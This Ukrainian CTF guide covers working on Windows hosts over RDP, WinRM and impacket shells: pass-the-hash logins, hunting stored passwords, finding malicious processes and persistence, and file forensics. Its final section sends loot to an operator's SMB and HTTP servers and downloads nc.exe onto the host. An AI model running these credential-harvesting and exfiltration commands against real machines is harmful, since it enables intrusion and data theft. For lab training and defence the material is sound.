# 🪟 WINDOWS / RDP — підключення без лагів і пошук даних

Для завдань «дається Windows-машина по RDP, знайди на ній купу даних». Remmina часто лагає — нижче
легші способи керувати з терміналу.

> **Швидко:** `ctf web` → вкладка **Connect** — вводиш IP/user/pass, воно саме сканує порти, перевіряє
> WinRM/SSH/RDP і дає готову команду + кнопку «відкрити шел». Нижче — те саме руками.

---

## Варіант A (рекомендований для «знайти дані»): без GUI, через шелл

Якщо є креди (логін/пароль або хеш), **GUI взагалі не потрібен** — бери консоль і шукай командами.
Це швидше за будь-який RDP.

```bash
# WinRM (порт 5985/5986) — найзручніший інтерактивний шелл:
evil-winrm -i TARGET -u user -p 'password'
#   всередині: upload file ; download file ; menu

# Impacket (порт 445), якщо WinRM закритий:
impacket-psexec   user:'password'@TARGET     # SYSTEM, галасливо
impacket-wmiexec  user:'password'@TARGET     # тихіше, напів-інтерактивно
impacket-smbexec  user:'password'@TARGET

# Pass-the-Hash (пароля нема, є NTLM-хеш):
evil-winrm -i TARGET -u user -H <NThash>
impacket-wmiexec -hashes :<NThash> user@TARGET

# Перевірити що працює й зібрати швидкий факт:
netexec smb TARGET -u user -p 'password' --shares
netexec winrm TARGET -u user -p 'password'
```

## Варіант B: легкий RDP-клієнт замість Remmina — `xfreerdp`

`xfreerdp` вантажить менше за Remmina, і лаги прибираються прапорцями. На цьому Arch бінарник
називається `xfreerdp3` (постав `freerdp` з pacman, якщо нема). Прапорці нижче — ті самі для v2/v3.

```bash
# базове підключення:
xfreerdp /v:TARGET /u:user /p:'password' /cert:ignore +clipboard /dynamic-resolution

# ПРОТИ ЛАГІВ — вимкнути всю красу й стиснути трафік:
xfreerdp /v:TARGET /u:user /p:'password' /cert:ignore +clipboard \
  /network:modem -themes -wallpaper -aero -window-drag -menu-anims -fonts \
  /bpp:16 /compression
```
- `/network:modem` — профіль для повільного каналу (сам вимикає анімації).
- `/bpp:16` — 16-бітний колір (менше даних).
- `-wallpaper -themes -aero …` — прибрати візуальні ефекти (головна причина лагів).
- `/drive:loot,/tmp/loot` — підмонтувати свою теку, щоб забирати файли «перетягуванням».
- `+clipboard` — спільний буфер обміну (копіпаст між Arch і Windows).

> Якщо лагає все одно — причина зазвичай у мережі/VPN, не в клієнті. Тоді **Варіант A** (шелл)
> надійніший: текст летить швидко навіть на поганому каналі.

---

## Проблема: не копіюється текст НА хост через RDP

Класична біда RDP. По черзі:

1. **Клієнт має дозволити буфер.** У `xfreerdp3` — прапорець `+clipboard` (вже є в командах вище).
   У Remmina — у налаштуваннях підключення ввімкни «Share clipboard» / «Спільний буфер».
2. **На хості помер `rdpclip.exe`.** Найчастіша причина, коли буфер «раптом перестав». Перезапусти
   його **в сесії на хості** (cmd/PowerShell):
   ```cmd
   taskkill /im rdpclip.exe /f
   rdpclip.exe
   ```
   Після цього копіпаст в обидva боки оживає, без переконекту.
3. **Якщо буфер усе одно не йде — обійди його.** Текст/файли на хост і без clipboard:
   - **Спільна тека (найзручніше):** `xfreerdp3 … /drive:share,/tmp/share` → на хості зʼявляється
     диск «share», кидаєш туди файл зі свого боку.
   - **SMB зі свого Arch:** у себе `impacket-smbserver pub /tmp/share -smb2support`, на хості
     `copy \\ТВІЙ_IP\pub\file C:\Temp\` або `net use \\ТВІЙ_IP\pub`.
   - **HTTP зі свого Arch:** у себе `python3 -m http.server 80`, на хості
     `powershell -c "iwr http://ТВІЙ_IP/file -OutFile C:\Temp\file"`.
   - **Короткий рядок:** збережи у файл і завантаж через `iwr`, бо вручну набирати довге — марудно.
4. **Радикальне рішення — не використовувати RDP для вводу.** Якщо є WinRM/SSH (Варіант A), у тебе
   звичайний термінал на Arch → **копіпаст працює нативно**, проблема зникає. Для «знайти і ввести
   як прапор» шелл узагалі зручніший за GUI.

---

## Команди Windows-терміналу для пошуку даних

Коли ти в шеллі (evil-winrm/psexec) або у вікні RDP відкрила PowerShell/cmd.

### PowerShell (раджу — потужніший за cmd)

```powershell
# де ти і хто ти:
whoami ; whoami /priv ; hostname ; ipconfig /all

# ХТО КОРИСТУВАЧІ та їхні теки:
Get-ChildItem C:\Users

# Знайти файли за іменем (рекурсивно, не падати на помилках доступу):
Get-ChildItem -Path C:\ -Recurse -Include *.txt,*.kdbx,*.config,*.xml,*.ini `
  -ErrorAction SilentlyContinue

# Знайти файли зі словом "flag" / "password" у НАЗВІ:
Get-ChildItem -Path C:\Users -Recurse -ErrorAction SilentlyContinue |
  Where-Object { $_.Name -match 'flag|pass|secret|cred' }

# Знайти файли, ВСЕРЕДИНІ яких є слово (аналог grep -r):
Get-ChildItem -Path C:\Users -Recurse -File -ErrorAction SilentlyContinue |
  Select-String -Pattern 'flag\{|password' -List

# Нещодавно змінені файли (часто — те, що поклали для завдання):
Get-ChildItem C:\Users -Recurse -File -ErrorAction SilentlyContinue |
  Sort-Object LastWriteTime -Descending | Select-Object FullName,LastWriteTime -First 30

# Типові схованки:
type "C:\Users\*\Desktop\*.txt"
Get-Content "$env:USERPROFILE\Desktop\flag.txt"
Get-ChildItem "$env:APPDATA","$env:LOCALAPPDATA" -Recurse -ErrorAction SilentlyContinue

# Реєстр (паролі autologon, RunOnce, PuTTY-сесії):
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
Get-ItemProperty "HKCU:\Software\SimonTatham\PuTTY\Sessions\*"

# Історія PowerShell (часто містить паролі/команди гравця):
Get-Content (Get-PSReadlineOption).HistorySavePath

# Браузерні/застосункові дані — шукай профілі:
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -ErrorAction SilentlyContinue
```

### cmd (якщо PowerShell недоступний)

```cmd
whoami /all
dir C:\Users\
dir /s /b C:\*.txt                        :: усі .txt рекурсивно, лише шляхи
where /r C:\ flag.txt                     :: знайти файл за іменем
findstr /s /i /m "flag{" C:\Users\*.*     :: файли, де є "flag{" (рекурсивно)
findstr /s /i /n "password" C:\inetpub\*  :: з номерами рядків
type "C:\Users\Public\Desktop\notes.txt"
```

### Windows event logs (.evtx) — через набір, без Windows

```bash
# якщо витягла .evtx до себе:
python3 $KIT/tools/evtx.py Security.evtx --logons        # події входу
python3 $KIT/tools/evtx.py System.evtx --id 7045 --stats # встановлення сервісів
```

---

## Знайти «злий» процес (і ввести його як прапор)

Типове завдання: на машині працює шкідливий процес, треба знайти й назвати його. Головне — **бачити
не лише імʼя, а шлях, батька і командний рядок**. Звичайний `tasklist` цього не дає — бери WMI/CIM.

> **Швидко:** `ctf web` → вкладка **Процеси**. Виконай на хості команду нижче (з `ConvertTo-Csv`),
> встав вивід — воно підсвітить підозрілі за цими ж прапорцями й покаже, **хто кого запустив**
> (ланцюжок батько→дитина). Детерміновано, без ШІ; це ранжування підозри, не оракул.

```powershell
# формат для вкладки «Процеси» (однозначний CSV):
Get-CimInstance Win32_Process |
  Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine |
  ConvertTo-Csv -NoTypeInformation
```

```powershell
# ПОВНА картина: імʼя, PID, батько, шлях до .exe, командний рядок
Get-CimInstance Win32_Process |
  Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine |
  Format-Table -Auto -Wrap

# процеси, що запущені НЕ з C:\Windows і НЕ з Program Files (найчастіше тут і ховається зло):
Get-CimInstance Win32_Process | Where-Object {
  $_.ExecutablePath -and $_.ExecutablePath -notmatch '\\Windows\\|\\Program Files'
} | Select Name,ProcessId,ExecutablePath,CommandLine | Format-Table -Auto -Wrap

# непідписані виконувані (зловмисне майже завжди без валідного підпису):
Get-Process | ForEach-Object {
  if ($_.Path) { $s=(Get-AuthenticodeSignature $_.Path).Status
    if ($s -ne 'Valid') { "{0,-25} {1}" -f $_.Name,$_.Path } }
}

# хто слухає мережу / стукає назовні — і який це PID:
netstat -ano | findstr LISTENING
Get-NetTCPConnection -State Established | Select LocalPort,RemoteAddress,RemotePort,OwningProcess
tasklist /fi "pid eq <PID>" /v        # зіставити PID → процес
```

### Як відрізнити злий від нормального — червоні прапорці

| Ознака | Нормально | Підозріло |
|---|---|---|
| **Шлях** | `C:\Windows\System32\svchost.exe` | той самий `svchost.exe`, але з `\Temp`, `\Users`, `\AppData`, `\ProgramData` |
| **Імʼя** | `svchost.exe`, `lsass.exe`, `csrss.exe` | майже-такі: `svch0st`, `scvhost`, `lsas.exe`, `csrsss` (одруківки) |
| **Батько** | `svchost` ← `services.exe`; `lsass` ← `wininit` | системне імʼя, а батько — `explorer.exe`, `cmd`, `powershell`, Office |
| **Командний рядок** | службові ключі | `-enc <base64>`, `-nop -w hidden`, `IEX`, `DownloadString`, URL, `certutil -urlcache` |
| **Підпис** | Valid (Microsoft) | NotSigned / HashMismatch |
| **Розташування/час** | давно встановлене | свіжостворене в `%TEMP%`, дивне імʼя типу `a.exe`, `svc123.exe` |
| **Мережа** | очікувані сервіси | listen на дивному порту / конект на зовнішній IP |

> Швидке правило: візьми системне імʼя (`svchost`, `lsass`, `services`, `winlogon`, `csrss`) і спитай
> себе — **чи з правильного воно шляху і чи правильний у нього батько?** 90% KotH-«злих процесів» —
> це або системне імʼя не з того місця, або одруківка в імені, або PowerShell з `-enc`.

### Персистентність — звідти процес і береться

```powershell
# автозапуск (Run-ключі):
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run","HKCU:\...\Run"
# служби з дивним шляхом бінарника:
Get-CimInstance Win32_Service | Where PathName -match 'Temp|Users|AppData|\.ps1|cmd' |
  Select Name,PathName,StartMode
# заплановані задачі:
Get-ScheduledTask | Where {$_.State -ne 'Disabled'} | Select TaskName,TaskPath
schtasks /query /fo LIST /v | findstr /i "Task To Run"
```

### Професійний інструмент — Sysinternals (поклади в офлайн-арсенал)

`procexp64.exe` (Process Explorer) — дерево процесів, підпис, командний рядок, мережа в одному вікні;
`autoruns64.exe` — усі точки автозапуску; `sigcheck.exe` — перевірка підписів; `tcpview.exe` — хто
на мережі. Завантаж Sysinternals Suite наперед (вдома) і залий на хост через `/drive` або HTTP.
У Process Explorer підсвічені: фіолетовий = упакований (часто зло), без підпису = перевір окремо.

---

## Знайти спеціальний файл

```powershell
# за іменем / розширенням (рекурсивно, не падати на правах):
Get-ChildItem C:\ -Recurse -Filter *.flag -ErrorAction SilentlyContinue
Get-ChildItem C:\ -Recurse -Include *.kdbx,*.ps1,*.bat,*.vbs -EA SilentlyContinue

# нещодавно створені/змінені (те, що «підкинули» під завдання):
Get-ChildItem C:\ -Recurse -File -EA SilentlyContinue |
  Where LastWriteTime -gt (Get-Date).AddDays(-7) |
  Sort LastWriteTime -Desc | Select FullName,LastWriteTime -First 40

# за вмістом (grep по файлах):
Get-ChildItem C:\Users -Recurse -File -EA SilentlyContinue |
  Select-String -Pattern 'flag\{|CTF\{' -List | Select Path,Line

# типові схованки: автозапуск, тимчасові, корзина, альтернативні потоки (ADS):
Get-ChildItem "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"
Get-ChildItem C:\Windows\Temp,$env:TEMP -EA SilentlyContinue
Get-Item C:\шлях\до\файлу -Stream * | Select Stream,Length   # приховане в ADS
```

---

## Знайти файл, який записав/змінив процес (і куди взагалі дивитися)

Windows не зберігає «хто записав цей файл» у самому файлі. Тому дивись двома шляхами:
**(A)** за часом/місцем — де і коли зʼявився файл; **(B)** за процесом — хто його тримає/писав.

### Куди дивитися (типові місця, де лишають файли)

```powershell
$env:TEMP ; $env:APPDATA ; $env:LOCALAPPDATA        # C:\Users\<u>\AppData\...
C:\Windows\Temp ; C:\ProgramData ; C:\Users\Public  # загальні «смітники»
"$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"   # автозапуск
C:\$Recycle.Bin ; "$env:USERPROFILE\Downloads"      # корзина, завантаження
# + альтернативні потоки (ADS) — приховане «в хвості» файлу:
Get-Item C:\path\file -Stream * | Select Stream,Length
```

### (A) За часом — таймлайн змін (найшвидше без інструментів)

```powershell
# нещодавно змінені/створені файли (те, що «підкинули»):
Get-ChildItem C:\ -Recurse -File -EA SilentlyContinue |
  Where LastWriteTime -gt (Get-Date).AddHours(-24) |
  Sort LastWriteTime -Desc | Select FullName,LastWriteTime,Length -First 50

# журнал змін NTFS (які саме файли створені/змінені/видалені + причина + час):
fsutil usn readjournal C: csv | more
#   reason: FileCreate / DataOverwrite / FileDelete — PID нема, але є точний файл і час
```

### (B) За процесом — хто тримає/писав файл

```powershell
# 1) хто ТРИМАЄ файл відкритим ЗАРАЗ (Sysinternals handle — поклади в офлайн-арсенал):
handle64 C:\path\suspdiv.dat        # → Process + PID
handle64 -p <PID>                   # зворотно: усі файли, відкриті цим процесом

# 2) Resource Monitor: resmon → вкладка Disk → "Disk Activity" = File + Image(процес)
# 3) Procmon (Sysinternals) — головний інструмент для «хто пише у файл»:
#    Filter → Path contains C:\path  ·  Operation is WriteFile/CreateFile → колонка Process Name+PID
#    (Capture увімкни ДО події; для подій до входу — Enable Boot Logging)

# 4) Sysmon, якщо стоїть на хості (запис файлів логуються з процесом):
Get-WinEvent -LogName Microsoft-Windows-Sysmon/Operational |
  Where Id -eq 11 | Select TimeCreated,Message -First 20     # Id 11 = FileCreate

# 5) без інструментів — кореляція за часом: час файлу ↔ який процес стартував тоді
Get-Process | Select Name,Id,Path,StartTime | Sort StartTime
Get-ChildItem C:\Windows\Prefetch\*.pf | Sort LastWriteTime -Desc | Select Name,LastWriteTime
```

### Як перевірити знайдений файл (нормальний чи підкинутий)

```powershell
Get-Item file | Select CreationTime,LastWriteTime,LastAccessTime  # timestomp? (Create ПІЗНІШЕ за Write — підозра)
Get-Content file -Stream Zone.Identifier    # звідки завантажено (URL джерела, якщо з інету)
Get-AuthenticodeSignature file | Select Status,SignerCertificate  # підпис
Get-FileHash file -Algorithm SHA256         # хеш → звір із відомим/базою
Select-String -Path file -Pattern 'flag\{|http|powershell|-enc'   # швидкий вміст
# sigcheck -a -h -e file   (Sysinternals: версія+підпис+хеші+entropy; висока entropy = упаковано)
```

> Зв'язка з «злим процесом»: знайшла підозрілий PID (вкладка **Процеси**) → `handle64 -p <PID>`
> покаже, які файли він відкрив/пише; а його `CommandLine`/cwd із `Get-CimInstance` підкаже, **куди** саме.

---

## Забрати знайдене до себе

```powershell
# з evil-winrm: просто `download C:\path\flag.txt`
# або підняти SMB у себе й скопіювати:                (у себе: impacket-smbserver share /tmp -smb2support)
copy C:\loot\file \\10.10.x.x\share\
# або HTTP:                                            (у себе: python3 -m http.server 80)
powershell -c "Invoke-WebRequest http://10.10.x.x/nc.exe -OutFile C:\Windows\Temp\nc.exe"
powershell -c "Invoke-RestMethod -Uri http://10.10.x.x/up -Method Put -InFile C:\loot\flag.txt"
```

> Якщо RDP-завдання не дає кредів, а треба саме увійти — дивись privesc/AD у
> [`../koth/koth_handbook_windows.md`](../koth/koth_handbook_windows.md).
